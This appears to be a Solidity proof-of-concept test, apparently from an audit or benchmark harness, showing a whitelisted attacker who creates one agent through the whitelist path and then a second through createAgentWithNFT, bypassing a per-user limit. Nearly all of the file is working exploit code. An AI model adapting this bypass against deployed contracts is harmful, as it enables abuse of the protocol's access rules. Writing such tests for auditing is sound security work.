// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L14_r1 is ExhibitHarness {
    address internal attacker = address(0xB0B);
    MockERC721 internal nft;
    uint256 internal constant TOKEN_ID_1 = 1;
    uint256 internal constant TOKEN_ID_2 = 2;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";

    function _setup() private {
        nft = new MockERC721();
        nft.mint(attacker, TOKEN_ID_1);
        nft.mint(attacker, TOKEN_ID_2);

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        bytes32 pid = projectId;

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(pid, PROPOSAL, address(0), SERVER, TOKEN_ID_1);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            PROPOSAL,
            address(0),
            SERVER,
            TOKEN_ID_2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
